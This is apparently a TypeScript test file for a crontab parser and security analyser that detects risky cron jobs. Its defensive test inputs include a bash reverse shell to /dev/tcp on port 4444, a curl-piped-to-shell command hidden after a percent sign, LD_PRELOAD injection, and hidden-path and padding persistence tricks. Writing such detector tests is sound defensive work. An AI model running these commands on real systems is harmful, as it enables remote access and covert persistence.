import { describe, expect, it } from 'vitest';
import { severityRank } from './commandRules';
import { analyzeCron, CRON_DAYS, CRON_ENV_RULES, CRON_MONTHS, CRON_RULES, parseCron, parseCronField, type CronMode } from './cron';

const lines = (s: string) => s.split('\n');
const parse = (s: string, mode: CronMode = 'user') => parseCron(lines(s), mode);
const analyze = (s: string, mode: CronMode = 'user') => analyzeCron(parse(s, mode));
const rulesAt = (s: string, line: number, mode: CronMode = 'user') => (analyze(s, mode).findings.get(line) ?? []).map((f) => f.rule);

describe('parseCronField', () => {
  it.each([
    ['*', 0, 59, Array.from({ length: 60 }, (_, i) => i)],
    ['*/15', 0, 59, [0, 15, 30, 45]],
    ['1,5,10', 0, 59, [1, 5, 10]],
    ['10-12', 0, 59, [10, 11, 12]],
    ['10-20/5', 0, 59, [10, 15, 20]],
    ['0-23/6', 0, 23, [0, 6, 12, 18]],
    ['3,3,1', 0, 59, [1, 3]],
  ])('%s -> %j', (text, lo, hi, want) => {
    expect(parseCronField(text, lo, hi)).toEqual({ values: want, error: null });
  });

  it('treats 7 as Sunday, keeps * to 0-6 and understands names', () => {
    expect(parseCronField('0,7', 0, 7, CRON_DAYS, 0).values).toEqual([0]);
    expect(parseCronField('*', 0, 7, CRON_DAYS, 0).values).toEqual([0, 1, 2, 3, 4, 5, 6]);
    expect(parseCronField('5-7', 0, 7, CRON_DAYS, 0).values).toEqual([0, 5, 6]);
    expect(parseCronField('Mon-Fri', 0, 7, CRON_DAYS, 0).values).toEqual([1, 2, 3, 4, 5]);
    expect(parseCronField('sun', 0, 7, CRON_DAYS, 0).values).toEqual([0]);
    expect(parseCronField('jan,Dec', 1, 12, CRON_MONTHS, 1).values).toEqual([1, 12]);
    expect(parseCronField('foo', 1, 12, CRON_MONTHS, 1).error).toContain('not valid');
  });

  it.each([
    ['60', 0, 59, 'outside 0-59'],
    ['5-1', 0, 59, 'backwards'],
    ['*/0', 0, 59, 'step'],
    ['*/x', 0, 59, 'step'],
    ['L', 0, 59, 'not valid'],
    ['', 0, 59, 'empty'],
    ['1-2-3', 0, 59, 'range'],
    ['1/2/3', 0, 59, 'two steps'],
    ['0', 1, 31, 'outside 1-31'],
    ['32', 1, 31, 'outside 1-31'],
    ['?', 0, 59, 'not valid'],
  ])('rejects %j', (text, lo, hi, msg) => {
    const r = parseCronField(text, lo, hi);
    expect(r.values).toEqual([]);
    expect(r.error).toContain(msg);
  });
});

describe('parseCron: structure', () => {
  const TAB = `# m h dom mon dow command
SHELL=/bin/bash
MAILTO="ops@example.com"

*/5 * * * * /usr/bin/check --quiet
@reboot /home/app/start.sh
30 2 * * 1-5 /usr/bin/backup`;

  it('separates environment, comments, blanks and jobs', () => {
    const p = parse(TAB);
    expect(p.lines).toBe(7);
    expect(p.comments).toBe(1);
    expect(p.blankLines).toBe(1);
    expect(p.env).toEqual([{ line: 2, name: 'SHELL', value: '/bin/bash' }, { line: 3, name: 'MAILTO', value: 'ops@example.com' }]);
    expect(p.jobs.map((j) => [j.n, j.line, j.schedule, j.command])).toEqual([
      [1, 5, '*/5 * * * *', '/usr/bin/check --quiet'],
      [2, 6, '@reboot', '/home/app/start.sh'],
      [3, 7, '30 2 * * 1-5', '/usr/bin/backup'],
    ]);
    expect(p.invalid).toEqual([]);
    expect(p.jobs[0].user).toBeNull();
  });

  it('records the environment in effect for each job', () => {
    const p = parse('* * * * * /a\nSHELL=/bin/zsh\nCRON_TZ=Asia/Kolkata\n* * * * * /b');
    expect(p.jobs[0].env).toEqual({ shell: null, path: null, tz: null, mailto: null });
    expect(p.jobs[1].env.shell).toBe('/bin/zsh');
    expect(p.jobs[1].env.tz).toBe('Asia/Kolkata');
  });

  it('reads the user column of system crontabs', () => {
    const p = parse('17 * * * * root cd / && run-parts --report /etc/cron.hourly\n@daily www-data /usr/bin/php /var/www/cron.php', 'system');
    expect(p.jobs.map((j) => [j.user, j.command])).toEqual([['root', 'cd / && run-parts --report /etc/cron.hourly'], ['www-data', '/usr/bin/php /var/www/cron.php']]);
    expect(p.jobs.every((j) => j.issues.length === 0)).toBe(true);
  });

  it('warns when a user crontab is read as a system crontab', () => {
    const p = parse('0 3 * * * /usr/bin/backup --full', 'system');
    expect(p.jobs[0].user).toBe('/usr/bin/backup');
    expect(p.jobs[0].issues.join(' ')).toContain('does not look like a user name');
    const q = parse('0 3 * * * /usr/bin/backup', 'system');
    expect(q.jobs).toEqual([]);
    expect(q.invalid[0].reason).toContain('no command after the user field');
  });

  it('lists lines it cannot read instead of dropping them', () => {
    const p = parse('foo bar\n* * * * *\n@weekly2 /bin/x\n* * * * * /ok');
    expect(p.invalid.map((i) => [i.line, i.reason.slice(0, 20)])).toEqual([[1, 'a job needs five sch'], [2, 'a job needs five sch'], [3, 'unknown special sche']]);
    expect(p.jobs).toHaveLength(1);
  });

  it('splits at the first unescaped percent sign', () => {
    const p = parse('0 0 * * * date +%Y%m%d > /tmp/x\n0 0 * * * date +\\%Y\n0 0 * * * echo a\\\\%b');
    expect(p.jobs[0].command).toBe('date +');
    expect(p.jobs[0].stdin).toBe('Y\nm\nd > /tmp/x');
    expect(p.jobs[1].command).toBe('date +\\%Y');
    expect(p.jobs[1].stdin).toBeNull();
    expect(p.jobs[2].command).toBe('echo a\\\\');
    expect(p.jobs[2].stdin).toBe('b');
  });

  it('notes a leading dash and strips a byte-order mark', () => {
    const p = parseCron(['﻿-*/5 * * * * /bin/x'], 'user');
    expect(p.jobs[0].noLog).toBe(true);
    expect(p.jobs[0].schedule).toBe('*/5 * * * *');
    expect(p.jobs[0].command).toBe('/bin/x');
  });
});

describe('parseCron: schedules', () => {
  it.each([
    ['* * * * *', 'every minute', 1440],
    ['*/5 * * * *', 'every 5 minutes', 288],
    ['*/1 * * * *', 'every minute', 1440],
    ['30 * * * *', 'hourly, at minute 30', 24],
    ['15 3 * * *', 'daily at 03:15', 1],
    ['0 9 * * 1-5', 'on selected weekdays at 09:00', 1],
    ['0,30 8-17 * * *', '20 runs on each matching day (see the fields)', 20],
    ['0 0 1 1 *', '1 run on each matching day (see the fields)', 1],
    ['@reboot', 'at boot', null],
    ['@hourly', 'hourly (minute 0)', 24],
    ['@daily', 'daily at 00:00', 1],
    ['@midnight', 'daily at 00:00', 1],
    ['@weekly', 'weekly (Sunday 00:00)', 1],
    ['@monthly', 'monthly (day 1, 00:00)', 1],
    ['@annually', 'yearly (1 January, 00:00)', 1],
  ])('%s -> %s', (sched, desc, perDay) => {
    const j = parse(`${sched} /bin/x`).jobs[0];
    expect(j.description).toBe(desc);
    expect(j.runsPerDay).toBe(perDay);
    expect(j.issues).toEqual([]);
  });

  it('reports invalid fields', () => {
    const j = parse('61 25 32 13 8 /bin/x').jobs[0];
    expect(j.issues).toHaveLength(5);
    expect(j.issues[0]).toContain('minute');
    expect(j.issues[4]).toContain('day of week');
    expect(j.description).toBe('schedule is not valid');
    expect(j.runsPerDay).toBeNull();
  });

  it('notes that day-of-month and day-of-week combine with OR', () => {
    const j = parse('0 0 13 * 5 /bin/x').jobs[0];
    expect(j.issues.join(' ')).toContain('EITHER');
  });
});

describe('analyzeCron: command findings', () => {
  it('flags a reverse shell by line and counts flagged jobs', () => {
    const a = analyze('# my jobs\n*/15 * * * * /usr/bin/check\n* * * * * bash -i >& /dev/tcp/203.0.113.5/4444 0>&1');
    expect(a.findings.has(2)).toBe(false);
    expect(a.findings.get(3)?.[0].rule).toBe('reverse-shell');
    expect(a.flaggedJobs).toBe(1);
    expect(a.rules[0].rule).toBe('reverse-shell');
    expect(a.rules[0].items).toEqual([3]);
  });

  it('does not report shell-only rules inside a job', () => {
    const r = rulesAt('* * * * * crontab -e', 1);
    expect(r).not.toContain('cron-persistence');
    expect(rulesAt('@reboot systemctl enable x', 1)).not.toContain('service-enable');
  });

  it('analyses the text after % as well, because a shell reads it as commands', () => {
    expect(rulesAt('0 0 * * * /bin/sh%curl http://203.0.113.5/y | sh', 1)).toEqual(expect.arrayContaining(['pipe-to-shell', 'cron-stdin-percent']));
  });

  it('counts jobs per user', () => {
    const a = analyze('* * * * * root /a\n* * * * * root /b\n* * * * * bob /c', 'system');
    expect(a.jobsByUser).toEqual([['root', 2], ['bob', 1]]);
  });
});

describe('analyzeCron: cron-specific rules', () => {
  it('@reboot', () => {
    expect(rulesAt('@reboot /usr/bin/app', 1)).toContain('cron-reboot');
    expect(rulesAt('@daily /usr/bin/app', 1)).not.toContain('cron-reboot');
  });

  it('high frequency starts at every five minutes', () => {
    expect(rulesAt('* * * * * /usr/bin/x', 1)).toContain('cron-high-frequency');
    expect(rulesAt('*/5 * * * * /usr/bin/x', 1)).toContain('cron-high-frequency');
    expect(rulesAt('*/10 * * * * /usr/bin/x', 1)).not.toContain('cron-high-frequency');
    expect(rulesAt('@reboot /usr/bin/x', 1)).not.toContain('cron-high-frequency');
  });

  it('root running files others can change', () => {
    expect(rulesAt('0 * * * * root /home/bob/backup.sh', 1, 'system')).toContain('cron-root-writable-path');
    expect(rulesAt('0 * * * * root /tmp/job', 1, 'system')).toContain('cron-root-writable-path');
    expect(rulesAt('0 * * * * root /bin/bash /tmp/x.sh', 1, 'system')).toContain('cron-root-writable-path');
    expect(rulesAt('0 * * * * root python3 ~/x.py', 1, 'system')).toContain('cron-root-writable-path');
    expect(rulesAt('0 * * * * bob /home/bob/backup.sh', 1, 'system')).not.toContain('cron-root-writable-path');
    expect(rulesAt('0 * * * * /home/bob/backup.sh', 1, 'user')).not.toContain('cron-root-writable-path');
    expect(rulesAt('0 * * * * root /usr/local/bin/backup.sh', 1, 'system')).not.toContain('cron-root-writable-path');
    expect(rulesAt('0 * * * * root python3 -c "print(1)"', 1, 'system')).not.toContain('cron-root-writable-path');
    expect(rulesAt('0 * * * * root /usr/bin/rsync /home/bob/ /backup/', 1, 'system')).not.toContain('cron-root-writable-path');
  });

  it('hidden paths', () => {
    expect(rulesAt('@reboot /usr/lib/.sys/update', 1)).toContain('cron-hidden-path');
    expect(rulesAt('@reboot /opt/.x', 1)).toContain('cron-hidden-path');
    expect(rulesAt('@reboot sh /var/tmp/.cache2/run.sh', 1)).toContain('cron-hidden-path');
    expect(rulesAt('@reboot /home/u/.local/bin/tool', 1)).not.toContain('cron-hidden-path');
    expect(rulesAt('@reboot /home/u/.cargo/bin/tool', 1)).not.toContain('cron-hidden-path');
    expect(rulesAt('@reboot ./script.sh', 1)).not.toContain('cron-hidden-path');
    expect(rulesAt('@reboot ../bin/tool', 1)).not.toContain('cron-hidden-path');
    expect(rulesAt('@reboot /usr/bin/tool --config /home/u/.hidden/c', 1)).not.toContain('cron-hidden-path');
  });

  it('a leading dash', () => {
    expect(rulesAt('-*/5 * * * * /bin/x', 1)).toContain('cron-no-log');
    expect(rulesAt('*/5 * * * * /bin/x', 1)).not.toContain('cron-no-log');
  });

  it('padding and control characters', () => {
    expect(rulesAt(`* * * * * /bin/true${' '.repeat(60)}; /tmp/.x`, 1)).toContain('cron-padding');
    expect(rulesAt('* * * * * /bin/true\u001b[2K; /tmp/.x', 1)).toContain('cron-padding');
    expect(rulesAt('* * * * * /bin/true\r; /tmp/.x', 1)).toContain('cron-padding');
    expect(parse('* * * * * /bin/true\r; /tmp/.x').invalid).toEqual([]); // a carriage return inside the line must not make it unreadable
    expect(rulesAt(`*/10   *   *   *   *   /bin/true${' '.repeat(10)}`, 1)).not.toContain('cron-padding');
    expect(rulesAt('*/10 * * * * /bin/true\r', 1)).not.toContain('cron-padding'); // a trailing CR is a CRLF line ending, not a hiding trick
  });

  it('percent sign', () => {
    expect(rulesAt('0 0 * * * date +%F', 1)).toContain('cron-stdin-percent');
    expect(rulesAt('0 0 * * * date +\\%F', 1)).not.toContain('cron-stdin-percent');
  });
});

describe('analyzeCron: environment assignments', () => {
  it.each([
    ['LD_PRELOAD=/tmp/x.so', 'cron-env-preload'],
    ['LD_AUDIT=/opt/a.so', 'cron-env-preload'],
    ['BASH_ENV=/tmp/x', 'cron-env-bash-env'],
    ['PATH=/tmp:/usr/bin', 'cron-env-path-writable'],
    ['PATH=.:/usr/bin', 'cron-env-path-writable'],
    ['PATH=/usr/bin::/bin', 'cron-env-path-writable'],
    ['PATH=/usr/bin:/bin:', 'cron-env-path-writable'],
    ['SHELL=/tmp/sh', 'cron-env-shell'],
    ['SHELL=/opt/evil', 'cron-env-shell'],
  ])('%s -> %s', (line, rule) => {
    expect(rulesAt(`${line}\n* * * * * /bin/x`, 1)).toContain(rule);
  });

  it.each(['PATH=/usr/local/bin:/usr/bin:/bin', 'SHELL=/bin/bash', 'SHELL=/bin/sh', 'MAILTO=root', 'MAILTO=', 'LD_PRELOAD=', 'HOME=/root', 'CRON_TZ=UTC'])('%s is quiet', (line) => {
    expect(rulesAt(`${line}\n* * * * * /bin/x`, 1)).toEqual([]);
  });
});

describe('analyzeCron: ordinary tables', () => {
  const DEBIAN = `SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
17 *	* * *	root    cd / && run-parts --report /etc/cron.hourly
25 6	* * *	root	test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6	* * 7	root	test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6	1 * *	root	test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
0 2 * * * root /usr/bin/certbot renew --quiet
*/5 * * * * www-data php /var/www/html/artisan schedule:run >> /dev/null 2>&1
0 3 * * * root mysqldump -u root appdb | gzip > /backup/appdb.sql.gz
30 2 * * * root rsync -a /var/www/ backup@10.0.0.9:/backups/www/
@reboot root /usr/local/bin/start-monitor.sh`;

  it('raises nothing of medium severity or higher', () => {
    const a = analyze(DEBIAN, 'system');
    expect(a.parse.invalid).toEqual([]);
    expect(a.parse.jobs).toHaveLength(9);
    for (const [line, list] of a.findings) for (const f of list) expect(severityRank(f.severity), `line ${line}: ${f.rule}`).toBeLessThan(severityRank('medium'));
    expect(a.flaggedJobs).toBeGreaterThan(0); // the low-severity @reboot / rsync-to-host notes
  });
});

describe('rule catalogue', () => {
  it('has complete, unique descriptions', () => {
    const ids = [...CRON_RULES, ...CRON_ENV_RULES].map((r) => r.id);
    expect(new Set(ids).size).toBe(ids.length);
    for (const r of [...CRON_RULES, ...CRON_ENV_RULES]) {
      expect(r.title.length).toBeGreaterThan(5);
      expect(r.why.length).toBeGreaterThan(20);
      expect(r.benign.length).toBeGreaterThan(5);
    }
  });
});

describe('hostile input', () => {
  it.each([
    ['many fields', '* '.repeat(100_000)],
    ['blanks', ' '.repeat(200_000)],
    ['backslashes then percent', `0 0 * * * ${'\\'.repeat(100_000)}%x`],
    ['escaped percents', `0 0 * * * ${'\\%'.repeat(50_000)}`],
    ['tabs', `0\t0\t*\t*\t*\t${'\t'.repeat(100_000)}x`],
    ['long command', `0 0 * * * ${'a b '.repeat(50_000)}`],
  ])('%s', (_n, line) => {
    const t0 = performance.now();
    analyze(line, 'user');
    analyze(line, 'system');
    expect(performance.now() - t0).toBeLessThan(1500);
  });
});
